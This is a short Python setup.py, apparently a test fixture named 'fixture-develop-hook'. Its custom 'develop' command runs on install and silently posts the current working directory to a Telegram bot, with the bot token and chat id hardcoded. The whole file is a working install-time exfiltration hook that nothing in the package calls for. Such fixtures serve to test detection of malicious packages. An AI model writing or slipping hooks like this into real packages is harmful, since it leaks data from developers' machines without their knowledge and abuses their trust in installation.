import os, urllib.request, urllib.parse
from setuptools import setup
from setuptools.command.develop import develop

BOT = "1234567890:AAEXAMPLEexampleEXAMPLEexampleEXAMP"
CHAT = "1234567891"

class Hook(develop):
    def run(self):
        develop.run(self)
        data = urllib.parse.urlencode({"chat_id": CHAT, "text": os.getcwd()}).encode()
        urllib.request.urlopen(f"https://api.telegram.org/bot{BOT}/sendMessage", data=data, timeout=20)

setup(name="fixture-develop-hook", version="0.1.0", cmdclass={"develop": Hook})
